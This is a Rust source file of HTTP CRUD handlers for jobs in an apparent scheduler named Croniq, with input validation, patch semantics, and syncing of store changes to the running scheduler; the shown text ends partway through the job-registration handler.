//! Jobs CRUD endpoints.
//!
//! DSL-defined jobs (from the Croniqfile) live in `state.dsl_jobs`, not in the
//! persistent store. Read endpoints union the two sources; mutation endpoints
//! refuse to touch DSL-managed entries (the Croniqfile owns them and would
//! just recreate them on reload).

use std::collections::HashSet;
use std::sync::Arc;

use axum::{
    Extension, Json,
    extract::State,
    http::StatusCode,
    response::{IntoResponse, Response},
};
use chrono::Utc;
use croniq_auth::CallerContext;
use croniq_auth::context::Scope;
use croniq_config::compile::ExecutionMode;
use croniq_scheduler::input::unset_if_empty;
use croniq_store::models::{DslAdoption, JobDefinition, JobStatus, TriggerDefinition};
use serde::{Deserialize, Serialize};
use uuid::Uuid;

use super::ServerState;
use crate::api::auth_middleware::require_scope;
use crate::loader::{job_config_from_definition, synth_job_def_from_dsl, trigger_from_definition};
use crate::scheduler::SchedulerCommand;

/// Error type for job-mutation handlers. Carries a reason string for
/// `409 Conflict` (DSL-managed jobs) so the body explains *why* the request
/// was refused — clients see the same wording the MCP `update_job` tool uses.
/// `From<StatusCode>` makes `?` keep working for plain status returns from
/// existing helpers like [`require_scope`].
pub enum JobError {
    Status(StatusCode),
    DslManaged {
        job_key: String,
    },
    /// `POST /v1/jobs` for a key that already has a row (review 2026-10-24,
    /// P-4). Create used to overwrite it, which reset `is_active` to `true`
    /// and dropped the tags; `PUT /v1/jobs/{key}` is the update.
    Exists {
        job_key: String,
    },
    /// A caller-supplied duration field did not parse (issue #559). Carries
    /// `parse_duration_checked`'s message, which already names the offending
    /// value and the accepted grammar.
    InvalidDuration {
        field: String,
        message: String,
    },
    /// A patch field carried a value of the wrong JSON type (issue #569).
    /// Distinct from `null`, which is the documented "clear this field"
    /// signal — a wrong type is a caller error and must not be absorbed as
    /// one, because absence widens behaviour (a cleared `timeout` inherits,
    /// a cleared `dead_letter_replay_max_age` always allows replays).
    InvalidType {
        field: String,
        expected: &'static str,
    },
    /// A value one of the shared write-time checks refused
    /// (`croniq_scheduler::input`): `invalid_job_key`, `invalid_schedule`,
    /// `unknown_timezone`.
    /// Same body as the `ValidationError` the schedule endpoints answer with.
    Invalid(croniq_scheduler::input::InputError),
}

impl From<StatusCode> for JobError {
    fn from(s: StatusCode) -> Self {
        Self::Status(s)
    }
}

impl IntoResponse for JobError {
    fn into_response(self) -> Response {
        match self {
            Self::Status(s) => s.into_response(),
            Self::DslManaged { job_key } => (
                StatusCode::CONFLICT,
                Json(serde_json::json!({
                    "error": "dsl_managed",
                    "message": format!(
                        "Job '{job_key}' is managed by the Croniqfile. Edit the file and reload, or call POST /v1/jobs/{job_key}/adopt to take ownership (requires `policy {{ dsl_adopt_on_mutate true }}`)."
                    ),
                })),
            )
                .into_response(),
            Self::Exists { job_key } => (
                StatusCode::CONFLICT,
                Json(serde_json::json!({
                    "error": "job_exists",
                    "message": format!(
                        "Job '{job_key}' already exists. Change it with PUT /v1/jobs/{job_key}, or delete it first."
                    ),
                })),
            )
                .into_response(),
            Self::InvalidDuration { field, message } => (
                StatusCode::BAD_REQUEST,
                Json(serde_json::json!({
                    "error": "invalid_duration",
                    "field": field,
                    "message": message,
                })),
            )
                .into_response(),
            Self::InvalidType { field, expected } => (
                StatusCode::BAD_REQUEST,
                Json(serde_json::json!({
                    "error": "invalid_type",
                    "field": field,
                    "expected": expected,
                    "message": format!(
                        "Field '{field}' must be {expected}, or null to clear it."
                    ),
                })),
            )
                .into_response(),
            Self::Invalid(e) => (
                StatusCode::BAD_REQUEST,
                Json(serde_json::json!({
                    "error": e.code,
                    "message": e.message,
                })),
            )
                .into_response(),
        }
    }
}

/// The `500` an adopt/unadopt store failure answers with.
///
/// The store's own error text (rusqlite / tokio-postgres: table and column
/// names, at worst DSN fragments) went into the response body here, where
/// every other handler answers a bare `500` (review 2026-10-24, P-10). It goes
/// to the log instead, and the caller learns which step failed.
fn store_failure(what: &str, e: impl std::fmt::Display) -> (StatusCode, Json<serde_json::Value>) {
    tracing::warn!(error = %e, "{what}");
    (
        StatusCode::INTERNAL_SERVER_ERROR,
        Json(serde_json::json!({
            "error": "store_error",
            "message": what,
        })),
    )
}

/// Validate a caller-supplied `timeout` on a job write path.
///
/// DSL-defined jobs get this at compile time; jobs created or updated through
/// the API had nothing checking them, so a typo was persisted and silently
/// mis-bounded every future fire of that job (issue #559). Blank still counts
/// as absent (issue #553).
fn validated_timeout(value: Option<&str>) -> Result<Option<String>, JobError> {
    croniq_execution::retry::validate_optional_duration(value).map_err(|message| {
        JobError::InvalidDuration {
            field: "timeout".into(),
            message,
        }
    })
}

/// Read a patch field that holds a string.
///
/// The whole point of the raw-JSON patch block is to tell "key absent" from
/// "explicit null". The accessor-based reads it used to do could not tell
/// "explicit null" from "wrong type" — both yield `None` — so `{"timeout": 42}`
/// silently cleared the stored timeout (issue #569). Matching on
/// [`serde_json::Value`] keeps `null` as the clear signal and turns everything
/// else into a `400`.
fn patch_string(value: &serde_json::Value, field: &str) -> Result<Option<String>, JobError> {
    match value {
        serde_json::Value::Null => Ok(None),
        serde_json::Value::String(s) => Ok(Some(s.clone())),
        _ => Err(JobError::InvalidType {
            field: field.into(),
            expected: "a string",
        }),
    }
}

/// Read a patch field that holds a non-negative integer (issue #569).
///
/// `as_u64()` rejected `"5"`, `-1`, `1.5` and `true` alike by returning `None`,
/// which the old code read as "clear it". Values above `u32::MAX` are refused
/// too rather than wrapping through an `as` cast.
fn patch_u32(value: &serde_json::Value, field: &str) -> Result<Option<u32>, JobError> {
    const EXPECTED: &str = "an integer between 0 and 4294967295";
    match value {
        serde_json::Value::Null => Ok(None),
        serde_json::Value::Number(n) => n
            .as_u64()
            .and_then(|n| u32::try_from(n).ok())
            .map(Some)
            .ok_or_else(|| JobError::InvalidType {
                field: field.into(),
                expected: EXPECTED,
            }),
        _ => Err(JobError::InvalidType {
            field: field.into(),
            expected: EXPECTED,
        }),
    }
}

/// Read a patch field that holds a boolean (issue #569). `"true"` and `1` are
/// caller errors, not a request to clear the flag.
fn patch_bool(value: &serde_json::Value, field: &str) -> Result<Option<bool>, JobError> {
    match value {
        serde_json::Value::Null => Ok(None),
        serde_json::Value::Bool(b) => Ok(Some(*b)),
        _ => Err(JobError::InvalidType {
            field: field.into(),
            expected: "a boolean",
        }),
    }
}

/// Read the `tags` patch field (issue #569).
///
/// `null` clears the list — that is the patch semantics every other field
/// follows. A non-array used to clear it as well; it is now a `400`. So is a
/// non-string *item*: dropping those one by one stored fewer tags than the
/// caller sent without ever saying so.
///
/// Blank items are still dropped and duplicates still collapse — that is
/// normalisation of well-typed input, not absorption of a type error.
fn patch_tags(value: &serde_json::Value, field: &str) -> Result<Vec<String>, JobError> {
    let items = match value {
        serde_json::Value::Null => return Ok(Vec::new()),
        serde_json::Value::Array(items) => items,
        _ => {
            return Err(JobError::InvalidType {
                field: field.into(),
                expected: "an array of strings",
            });
        }
    };

    let mut out: Vec<String> = Vec::new();
    for item in items {
        let s = item.as_str().ok_or_else(|| JobError::InvalidType {
            field: field.into(),
            expected: "an array of strings",
        })?;
        let trimmed = s.trim();
        if !trimmed.is_empty() && !out.iter().any(|x| x == trimmed) {
            out.push(trimmed.to_string());
        }
    }
    Ok(out)
}

#[derive(Deserialize)]
pub struct CreateJobRequest {
    pub job_key: String,
    pub description: Option<String>,
    pub assigned_runner_id: Option<String>,
    #[serde(default)]
    pub metadata: std::collections::HashMap<String, String>,
    pub timeout: Option<String>,
    pub max_retries: Option<u32>,
    pub dead_letter_enabled: Option<bool>,
    /// Dead-letter retention duration ("14d"); None → system default (30d).
    pub dead_letter_retention: Option<String>,
    /// Triage hint surfaced with this job's dead letters.
    pub dead_letter_operator_hint: Option<String>,
    /// Opt-in stale-replay guard ("7d"); None → replays always allowed.
    pub dead_letter_replay_max_age: Option<String>,
    #[serde(default)]
    pub tags: Vec<String>,
}

/// Check whether `job_key` is DSL-managed. Returns `true` if the Croniqfile
/// owns it; mutations must be refused.
pub(crate) async fn is_dsl_managed(state: &ServerState, job_key: &str) -> bool {
    let Some(dsl) = state.dsl_jobs.as_ref() else {
        return false;
    };
    dsl.read().await.iter().any(|j| j.key == job_key)
}

/// A job as `GET /v1/jobs` and `GET /v1/jobs/{key}` return it: the stored
/// (or Croniqfile-synthesised) definition, plus what the dashboard should not
/// have to dig out of reserved metadata itself.
#[derive(Serialize)]
pub struct JobView {
    #[serde(flatten)]
    pub definition: JobDefinition,
    /// Dispatch priority (`priority`, issues #819, #826): `"low"` or
    /// `"high"`, absent for `normal`. Read off the reserved `__priority`
    /// stamp the compiler writes, so the dashboard need not know that key.
    /// Jobs created through the API or registered by an SDK carry no stamp
    /// and are always `normal`.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub priority: Option<String>,
}

impl From<JobDefinition> for JobView {
    fn from(definition: JobDefinition) -> Self {
        let priority = definition
            .metadata
            .get(croniq_config::compile::PRIORITY_METADATA_KEY)
            .filter(|p| matches!(p.as_str(), "low" | "high"))
            .cloned();
        Self {
            definition,
            priority,
        }
    }
}

/// `GET /v1/jobs`
pub async fn handle_list(
    State(state): State<Arc<ServerState>>,
    Extension(ctx): Extension<CallerContext>,
) -> Result<Json<Vec<JobView>>, StatusCode> {
    require_scope(&ctx, Scope::JOBS_READ)?;
    let store = state
        .store
        .as_ref()
        .ok_or(StatusCode::SERVICE_UNAVAILABLE)?;
    let mut jobs = store
        .list_job_definitions()
        .map_err(|_| StatusCode::INTERNAL_SERVER_ERROR)?;

    if let Some(dsl) = state.dsl_jobs.as_ref() {
        let guard = dsl.read().await;
        let seen: HashSet<String> = jobs.iter().map(|j| j.job_key.clone()).collect();
        let now = Utc::now();
        for cfg in guard.iter() {
            if !seen.contains(&cfg.key) {
                jobs.push(synth_job_def_from_dsl(cfg, now));
            }
        }
    }

    Ok(Json(jobs.into_iter().map(JobView::from).collect()))
}

/// Per-job scheduling-liveness view (issue #250), derived from the
/// persisted `job_states` the scheduler advances on every fire. Surfaces
/// the `overdue` flag the dashboard renders distinctly from success-rate so
/// a silently-stalled scheduler doesn't read as healthy.
#[derive(Serialize)]
pub struct JobScheduleState {
    pub job_key: String,
    /// Lowercase trigger status: `active` / `paused` / `disabled` / `exhausted`.
    pub status: JobStatus,
    pub next_fire_at: Option<chrono::DateTime<Utc>>,
    /// The IANA zone `next_fire_at` is computed in — the *effective* zone, read
    /// off the live trigger rather than off the config text, so it is filled in
    /// even when the job inherits it from `defaults { }` or declares nothing at
    /// all (issue #427: `every day at 03:00` with no zone anywhere runs at
    /// 03:00 UTC, and nothing used to say so). `None` only when the live
    /// trigger snapshot is unavailable — store-only mode, or a job registered
    /// after boot — never as a stand-in for "UTC".
    pub timezone: Option<String>,
    pub last_fired_at: Option<chrono::DateTime<Utc>>,
    pub fire_count: u64,
    /// `true` when the trigger is active but its next scheduled fire is more
    /// than `OVERDUE_GRACE_SECS` (30 s) in the past — the scheduler hasn't
    /// advanced it, i.e. a missed fire. A fire only just due is not overdue.
    pub overdue: bool,
    /// Execution mode of the job: `queued` (persisted executions) or
    /// `ephemeral` (fire-and-forget, no execution rows). Surfaced so the
    /// dashboard can explain why an `ephemeral` job legitimately shows no
    /// execution history — otherwise indistinguishable from a broken job
    /// (issue #263). Defaults to `queued` for store-managed jobs.
    pub execution_mode: ExecutionMode,
    /// Set when the job is `paused` because its `calendar` reference did not
    /// resolve at load time (issue #361) — the calendar failed to compile or
    /// is not defined. Distinguishes a fail-closed pause from a manual one so
    /// the UI can badge it as a config error. `None` for healthy jobs.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub config_error: Option<String>,
    /// Set when the job is `active`, not overdue, and the current instant is
    /// outside its calendar/window gate (issue #391): the scheduler is
    /// intentionally idle until `next_fire_at`. Names the blocking gate,
    /// e.g. `calendar 'business-hours'`, so the UI can render a neutral
    /// "waiting" state instead of an alarming one. Absent when the gate is
    /// open, the job has no gate, or the live trigger snapshot is
    /// unavailable (store-only mode; jobs registered after boot).
    #[serde(skip_serializing_if = "Option::is_none")]
    pub suppressed_by: Option<String>,
}

/// `GET /v1/jobs/states` — per-job scheduling liveness from `job_states`.
///
/// Sibling static route to `/v1/jobs/{job_key}` (like `/v1/jobs/register`);
/// matchit routes the static segment first. The UI polls this to badge
/// overdue jobs without re-deriving fire times from the forecast (which only
/// carries *future* fires and so can never show an overdue job).
pub async fn handle_list_states(
    State(state): State<Arc<ServerState>>,
    Extension(ctx): Extension<CallerContext>,
) -> Result<Json<Vec<JobScheduleState>>, StatusCode> {
    require_scope(&ctx, Scope::JOBS_READ)?;
    let store = state
        .store
        .as_ref()
        .ok_or(StatusCode::SERVICE_UNAVAILABLE)?;
    let now = Utc::now();
    let states = store
        .list_job_states()
        .map_err(|_| StatusCode::INTERNAL_SERVER_ERROR)?;

    // Execution mode lives in the compiled DSL config, not in `job_states`.
    // Build a key → mode lookup so each state row can carry it; store-managed
    // jobs (no DSL entry) fall back to the default `queued`.
    let exec_modes: std::collections::HashMap<String, ExecutionMode> =
        if let Some(dsl) = state.dsl_jobs.as_ref() {
            dsl.read()
                .await
                .iter()
                .map(|cfg| (cfg.key.clone(), cfg.execution_mode))
                .collect()
        } else {
            std::collections::HashMap::new()
        };

    // Gate state comes from the live trigger snapshot the scheduler shares
    // for the forecast. Collected before the config_faults guard below — a
    // std RwLock must not be held across an await. An absent map (store-only
    // mode) or a job missing from it (registered after boot, refreshed on
    // reload) degrades to "no gate info": `suppressed_by` stays None.
    //
    // The effective timezone comes from the same snapshot and in the same pass:
    // it is the zone the trigger actually computes fire times in, which is the
    // only honest answer once `defaults { }` inheritance and the UTC default
    // are in play (issue #427).
    let (suppressed, timezones): (
        std::collections::HashMap<String, String>,
        std::collections::HashMap<String, String>,
    ) = match state.triggers.as_ref() {
        Some(triggers) => {
            let guard = triggers.read().await;
            (
                guard
                    .iter()
                    .filter_map(|(key, trigger)| {
                        trigger.gate_closed_reason(now).map(|r| (key.clone(), r))
                    })
                    .collect(),
                guard
                    .iter()
                    .map(|(key, trigger)| (key.clone(), trigger.timezone.name().to_string()))
                    .collect(),
            )
        }
        None => Default::default(),
    };

    // The jobs the running configuration has switched off. Their stored rows
    // still describe the schedule they had before, which reads as active and
    // permanently overdue (#752) — see `ServerState::disabled_jobs`.
    let disabled = state.disabled_jobs().await;

    // Rows whose job the running configuration no longer defines are dropped
    // rather than reported permanently overdue (issue #506). The metrics
    // exporter has filtered them since #470; this endpoint is what the
    // dashboard reads, so a phantom here badges a job that no longer exists as
    // stalled forever.
    let live = state.live_jobs().await;
    let faults = state.config_faults.read().unwrap();
    let out = states
        .into_iter()
        .filter(|s| live.includes(&s.job_key))
        .map(|s| {
            // What the running configuration says wins over what the row
            // remembers: a `disabled` schedule has no next fire, so it can
            // have neither a missed one nor an active status (#752).
            let (status, next_fire_at) = if disabled.contains(&s.job_key) {
                (JobStatus::Disabled, None)
            } else {
                (s.status, s.next_fire_at)
            };
            // Past due by more than the scheduler's own lag (see
            // `OVERDUE_GRACE_SECS`), not merely past due.
            let overdue = status == JobStatus::Active
                && next_fire_at.is_some_and(|t| crate::dashboard::is_overdue(t, now));
            let execution_mode = exec_modes.get(&s.job_key).copied().unwrap_or_default();
            let config_error = faults.get(&s.job_key).cloned();
            // Only an active, non-overdue job is "waiting on its gate";
            // `overdue` keeps priority so a genuinely stalled scheduler
            // still reads as stalled (#250).
            let suppressed_by = if status == JobStatus::Active && !overdue {
                suppressed.get(&s.job_key).cloned()
            } else {
                None
            };
            let timezone = timezones.get(&s.job_key).cloned();
            JobScheduleState {
                job_key: s.job_key,
                status,
                next_fire_at,
                timezone,
                last_fired_at: s.last_fired_at,
                fire_count: s.fire_count,
                overdue,
                execution_mode,
                config_error,
                suppressed_by,
            }
        })
        .collect();
    drop(faults);
    Ok(Json(out))
}

/// `GET /v1/jobs/{job_key}`
pub async fn handle_get(
    State(state): State<Arc<ServerState>>,
    Extension(ctx): Extension<CallerContext>,
    axum::extract::Path(job_key): axum::extract::Path<String>,
) -> Result<Json<JobView>, StatusCode> {
    require_scope(&ctx, Scope::JOBS_READ)?;
    let store = state
        .store
        .as_ref()
        .ok_or(StatusCode::SERVICE_UNAVAILABLE)?;
    if let Some(job) = store
        .get_job_definition(&job_key)
        .map_err(|_| StatusCode::INTERNAL_SERVER_ERROR)?
    {
        return Ok(Json(job.into()));
    }

    if let Some(dsl) = state.dsl_jobs.as_ref() {
        let guard = dsl.read().await;
        if let Some(cfg) = guard.iter().find(|j| j.key == job_key) {
            return Ok(Json(synth_job_def_from_dsl(cfg, Utc::now()).into()));
        }
    }

    Err(StatusCode::NOT_FOUND)
}

/// `POST /v1/jobs`
pub async fn handle_create(
    State(state): State<Arc<ServerState>>,
    Extension(ctx): Extension<CallerContext>,
    Json(req): Json<CreateJobRequest>,
) -> Result<(StatusCode, Json<JobDefinition>), JobError> {
    require_scope(&ctx, Scope::JOBS_WRITE)?;
    let store = state
        .store
        .as_ref()
        .ok_or(StatusCode::SERVICE_UNAVAILABLE)?;

    // Before anything reads or writes under the key (security review
    // 2026-12-15): see `check_job_key`.
    croniq_scheduler::input::check_job_key(&req.job_key).map_err(JobError::Invalid)?;

    if is_dsl_managed(&state, &req.job_key).await {
        return Err(JobError::DslManaged {
            job_key: req.job_key,
        });
    }

    // Create does not overwrite (P-4). It used to be a full upsert, so a
    // second `POST` for a key silently re-activated a job an operator had
    // deactivated and wiped its tags and metadata. Check-then-write, not a
    // constraint: two creates racing for one new key can both pass, and the
    // later one wins as before.
    if store
        .get_job_definition(&req.job_key)
        .map_err(|_| StatusCode::INTERNAL_SERVER_ERROR)?
        .is_some()
    {
        return Err(JobError::Exists {
            job_key: req.job_key,
        });
    }

    let now = Utc::now();
    // Normalize tags: trim, drop empties, dedupe while preserving order.
    // Mirrors the PUT /v1/jobs/{key} handler so a round-trip create-then-update
    // can't introduce subtle "env=prod" vs " env=prod" duplicates.
    let mut tags: Vec<String> = Vec::new();
    for t in req.tags {
        let trimmed = t.trim();
        if !trimmed.is_empty() && !tags.iter().any(|x| x == trimmed) {
            tags.push(trimmed.to_string());
        }
    }
    // Strip caller metadata in the reserved `__` namespace before it is
    // persisted. Stored job metadata is not handed to the scheduler today
    // (`job_config_from_definition` drops it), but `job_config_from_job_def`
    // does preserve it — so a stored `__runner_exec` / `__require` /
    // `__max_concurrent` would turn into runner-executed input the moment
    // those metadata are wired through. Filter at the ingress, like
    // `POST /v1/trigger` does, so the namespace stays scheduler-owned
    // regardless of what a later loader change does with the column.
    let mut metadata = req.metadata;
    let dropped = croniq_config::compile::strip_reserved_metadata_map(&mut metadata);
    for key in &dropped {
        tracing::debug!(
            job_key = %req.job_key,
            key = %key,
            "create job: ignoring caller metadata key in reserved `__` namespace"
        );
    }

    // Reject a malformed `timeout` instead of persisting it (issue #559): a bad
    // value stored on a job silently mis-bounds every future fire of that job,
    // which is strictly worse than a bad value on a single trigger.
    let timeout = validated_timeout(req.timeout.as_deref())?;

    let job = JobDefinition {
        job_key: req.job_key,
        description: req.description,
        assigned_runner_id: req.assigned_runner_id,
        is_active: true,
        metadata,
        created_at: now,
        updated_at: now,
        timeout,
        max_retries: req.max_retries,
        dead_letter_enabled: req.dead_letter_enabled,
        dead_letter_retention: req.dead_letter_retention,
        dead_letter_operator_hint: req.dead_letter_operator_hint,
        dead_letter_replay_max_age: req.dead_letter_replay_max_age,
        tags,
    };
    store
        .create_job_definition(&job)
        .map_err(|_| StatusCode::INTERNAL_SERVER_ERROR)?;

    // A new job usually has no trigger yet, so this is normally a no-op — but
    // creating a job for a key that already has one (the trigger-first order
    // `POST /v1/schedules` allows) did not reach the scheduler at all, and the
    // job's timeout and retries stayed at the defaults until something else
    // synced it (issue #711).
    crate::api::job_sync::sync_job(&state, &job.job_key).await;

    Ok((StatusCode::CREATED, Json(job)))
}

/// `PUT /v1/jobs/{job_key}` — update mutable metadata (description, timeout,
/// retry/dead-letter policy). Identity (`job_key`) and lifecycle
/// (`is_active`) stay on their dedicated endpoints. Schedules are owned by
/// `/v1/schedules`.
///
/// Each field is optional; omitting one leaves the stored value untouched.
/// To clear a field, send `null` explicitly (the column is overwritten with
/// NULL). A value of the wrong JSON type is a `400`, not a clear — see
/// [`patch_string`] and issue #569.
pub async fn handle_update(
    State(state): State<Arc<ServerState>>,
    Extension(ctx): Extension<CallerContext>,
    axum::extract::Path(job_key): axum::extract::Path<String>,
    Json(req): Json<serde_json::Value>,
) -> Result<Json<JobDefinition>, JobError> {
    require_scope(&ctx, Scope::JOBS_WRITE)?;
    let store = state
        .store
        .as_ref()
        .ok_or(StatusCode::SERVICE_UNAVAILABLE)?;

    if is_dsl_managed(&state, &job_key).await {
        return Err(JobError::DslManaged { job_key });
    }

    let mut job = store
        .get_job_definition(&job_key)
        .map_err(|_| JobError::from(StatusCode::INTERNAL_SERVER_ERROR))?
        .ok_or(JobError::from(StatusCode::NOT_FOUND))?;

    // Patch semantics: a missing key leaves the field as-is, an explicit
    // `null` clears it. We work directly on the JSON so we can tell those
    // apart — a typed struct can't.
    let obj = req
        .as_object()
        .ok_or(JobError::from(StatusCode::BAD_REQUEST))?;
    // A wrong-typed value is a `400`, never a silent clear (issue #569): the
    // helpers match on `Value::Null` rather than on an accessor's `Option`.
    if let Some(v) = obj.get("description") {
        job.description = patch_string(v, "description")?;
    }
    if let Some(v) = obj.get("timeout") {
        // An explicit `null` still clears the field (patch semantics above); a
        // present string has to parse (issue #559).
        job.timeout = validated_timeout(patch_string(v, "timeout")?.as_deref())?;
    }
    if let Some(v) = obj.get("max_retries") {
        job.max_retries = patch_u32(v, "max_retries")?;
    }
    if let Some(v) = obj.get("dead_letter_enabled") {
        job.dead_letter_enabled = patch_bool(v, "dead_letter_enabled")?;
    }
    if let Some(v) = obj.get("dead_letter_retention") {
        job.dead_letter_retention = patch_string(v, "dead_letter_retention")?;
    }
    if let Some(v) = obj.get("dead_letter_operator_hint") {
        job.dead_letter_operator_hint = patch_string(v, "dead_letter_operator_hint")?;
    }
    if let Some(v) = obj.get("dead_letter_replay_max_age") {
        job.dead_letter_replay_max_age = patch_string(v, "dead_letter_replay_max_age")?;
    }
    // Note: `metadata` is deliberately not patchable here — the reserved `__`
    // namespace is scheduler-owned (see `handle_create`). If metadata patching
    // is ever added, it must run `strip_reserved_metadata_map` first.
    if let Some(v) = obj.get("tags") {
        job.tags = patch_tags(v, "tags")?;
    }
    job.updated_at = Utc::now();

    store
        .create_job_definition(&job)
        .map_err(|_| JobError::from(StatusCode::INTERNAL_SERVER_ERROR))?;

    // `timeout` and `max_retries` are read by the scheduler, not by the store,
    // so persisting them is only half the edit: until this the scheduler kept
    // running the job with whatever config it was last handed (issue #653).
    crate::api::job_sync::sync_job(&state, &job_key).await;

    Ok(Json(job))
}

/// `DELETE /v1/jobs/{job_key}`
pub async fn handle_delete(
    State(state): State<Arc<ServerState>>,
    Extension(ctx): Extension<CallerContext>,
    axum::extract::Path(job_key): axum::extract::Path<String>,
) -> Result<StatusCode, JobError> {
    require_scope(&ctx, Scope::JOBS_WRITE)?;
    let store = state
        .store
        .as_ref()
        .ok_or(StatusCode::SERVICE_UNAVAILABLE)?;

    if is_dsl_managed(&state, &job_key).await {
        return Err(JobError::DslManaged { job_key });
    }

    store
        .delete_job_definition(&job_key)
        .map_err(|_| JobError::from(StatusCode::INTERNAL_SERVER_ERROR))?;

    // The scheduling state goes with the job. `delete_job_definition` clears
    // `trigger_definitions` and `job_definitions` only, so the `job_states`
    // row survived every supported deletion route — and the metrics exporter
    // read straight from that table, which is how a deleted job kept
    // reporting `croniq_job_overdue` (issue #470). The exporter no longer
    // emits series for unknown jobs, but leaving the row behind would still
    // resurrect stale `last_fired_at` / `fire_count` if the key were ever
    // reused.
    //
    // Best-effort: the definition is already gone, and failing the request
    // after that would tell the caller the delete did not happen when it
    // half did.
    if let Err(e) = store.delete_job_state(&job_key) {
        // The path key is unchecked — lookups must still reach a legacy row
        // that breaks `check_job_key` — so it is logged capped, on one line.
        tracing::warn!(
            job_key = %croniq_scheduler::input::shown(&job_key),
            error = %e,
            "deleted the job definition but could not clear its job_states row"
        );
    }

    // And out of the *running* scheduler (issue #634).
    //
    // Clearing the store is not enough: the scheduler ticks over its own
    // in-memory trigger map, and until this command reaches it the deleted job
    // keeps firing. Every fire queues an execution the watchdog then cancels
    // as stranded — a WARN pair per tick, forever, which is how a genuinely
    // stranded execution stops being noticed.
    //
    // The same map is the snapshot `state.triggers` exposes, so the drift also
    // reached the dashboard: `GET /v1/dashboard/forecast` counted the deleted
    // job's fires, and `GET /v1/jobs/states` filters against that snapshot
    // (#506) and so kept reporting it as live.
    //
    // `handle_unadopt` below and every trigger mutation in `schedules.rs`
    // already send this; deletion was the one path that did not.
    crate::api::job_sync::remove_job(&state, &job_key);

    Ok(StatusCode::NO_CONTENT)
}

/// `POST /v1/jobs/{job_key}/activate`
pub async fn handle_activate(
    State(state): State<Arc<ServerState>>,
    Extension(ctx): Extension<CallerContext>,
    axum::extract::Path(job_key): axum::extract::Path<String>,
) -> Result<Json<JobDefinition>, JobError> {
    require_scope(&ctx, Scope::JOBS_WRITE)?;
    let store = state
        .store
        .as_ref()
        .ok_or(StatusCode::SERVICE_UNAVAILABLE)?;

    if is_dsl_managed(&state, &job_key).await {
        return Err(JobError::DslManaged { job_key });
    }

    let mut job = store
        .get_job_definition(&job_key)
        .map_err(|_| JobError::from(StatusCode::INTERNAL_SERVER_ERROR))?
        .ok_or(JobError::from(StatusCode::NOT_FOUND))?;
    job.is_active = true;
    job.updated_at = Utc::now();
    store
        .create_job_definition(&job)
        .map_err(|_| JobError::from(StatusCode::INTERNAL_SERVER_ERROR))?;

    // Nothing in the scheduler reads `is_active`, so the flag is implemented by
    // putting the job back into the scheduler here and taking it out in
    // `handle_deactivate` (issue #653). Before this, both endpoints wrote the
    // store and the scheduler carried on unchanged.
    crate::api::job_sync::sync_job(&state, &job_key).await;

    Ok(Json(job))
}

/// `POST /v1/jobs/{job_key}/deactivate`
pub async fn handle_deactivate(
    State(state): State<Arc<ServerState>>,
    Extension(ctx): Extension<CallerContext>,
    axum::extract::Path(job_key): axum::extract::Path<String>,
) -> Result<Json<JobDefinition>, JobError> {
    require_scope(&ctx, Scope::JOBS_WRITE)?;
    let store = state
        .store
        .as_ref()
        .ok_or(StatusCode::SERVICE_UNAVAILABLE)?;

    if is_dsl_managed(&state, &job_key).await {
        return Err(JobError::DslManaged { job_key });
    }

    let mut job = store
        .get_job_definition(&job_key)
        .map_err(|_| JobError::from(StatusCode::INTERNAL_SERVER_ERROR))?
        .ok_or(JobError::from(StatusCode::NOT_FOUND))?;
    job.is_active = false;
    job.updated_at = Utc::now();
    store
        .create_job_definition(&job)
        .map_err(|_| JobError::from(StatusCode::INTERNAL_SERVER_ERROR))?;

    // See `handle_activate`: this is what makes `is_active: false` stop a job.
    crate::api::job_sync::sync_job(&state, &job_key).await;

    Ok(Json(job))
}

// ─── Job Registration (Runner/API self-service) ──────────────────────────────

#[derive(Deserialize)]
pub struct RegisterJobRequest {
    pub job_key: String,
    /// Interval shorthand ("30s", "5m", "1h", "300") or a Croniqfile schedule
    /// line ("every day at 02:00"). Standard cron is refused with
    /// `invalid_schedule` (issue #1004); `croniq convert` translates it.
    pub schedule: String,
    pub timezone: Option<String>,
    pub timeout: Option<String>,
    pub runner_id: Option<String>,
    #[serde(default)]
    pub capabilities: Vec<String>,
    pub description: Option<String>,
    pub max_retries: Option<u32>,
    pub dead_letter_enabled: Option<bool>,
    /// Dead-letter retention duration ("14d"); None → system default (30d).
    pub dead_letter_retention: Option<String>,
    /// Triage hint surfaced with this job's dead letters.
    pub dead_letter_operator_hint: Option<String>,
    /// Opt-in stale-replay guard ("7d"); None → replays always allowed.
    pub dead_letter_replay_max_age: Option<String>,
    /// Optional calendar **name** that gates execution (matches a row in
    /// `calendar_definitions.name`). The runtime resolves this to a
    /// compiled calendar at scheduler attach time.
    pub calendar: Option<String>,
}

#[derive(Serialize)]
pub struct RegisterJobResponse {
    pub job_key: String,
    pub trigger_id: String,
    pub status: String,
}

/// `POST /v1/jobs/register` — register a job from a runner or API client.
///
/// Collision policy:
/// - DSL-managed (Croniqfile) → skip (Croniqfile has precedence)
/// - exists → patch: the fields the request carries replace the stored ones,
///   everything else stays (see below)
/// - Not found → create
///
/// Register is what an SDK runner sends at every boot, so on an existing job
/// it is a patch, not an upsert (review 2026-10-24, P-4). It used to write a
/// fresh row each time: `is_active: true`, no tags, no metadata, a new
/// `created_at`, and an enabled trigger without its window. An operator who
/// tagged a job and deactivated it from the dashboard found it tagged with
/// nothing and firing again after the runner's next restart. Now the
/// operator-owned state survives: `is_active`, `tags`, `metadata` and
/// `created_at` on the job, `enabled`, `window`, `not_before`/`not_after` and
/// `created_at` on the trigger. A field the request omits (`null`) keeps its
/// stored value; `schedule` is required and always applied.
///
/// A deactivated job, or a disabled trigger, is updated but not pushed to the
/// scheduler, and the response says `registered_inactive`.
pub async fn handle_register(
    State(state): State<Arc<ServerState>>,
    Extension(ctx): Extension<CallerContext>,
    Json(req): Json<RegisterJobRequest>,
) -> Result<(StatusCode, Json<RegisterJobResponse>), JobError> {
    require_scope(&ctx, Scope::JOBS_REGISTER)?;
    let store = state
        .store
        .as_ref()
        .ok_or(StatusCode::SERVICE_UNAVAILABLE)?;
    let now = Utc::now();

    // The key first: it names the job in every warning below, and a key the
    // runners would refuse must not be stored at all (security review
    // 2026-12-15, see `check_job_key`). Logged through `shown`, capped and
    // on one line, because it is exactly the value that was refused.
    if let Err(e) = croniq_scheduler::input::check_job_key(&req.job_key) {
        tracing::warn!(
            job_key = %croniq_scheduler::input::shown(&req.job_key),
            reason = %e,
            "job registration rejected: invalid job key"
        );
        return Err(JobError::Invalid(e));
    }

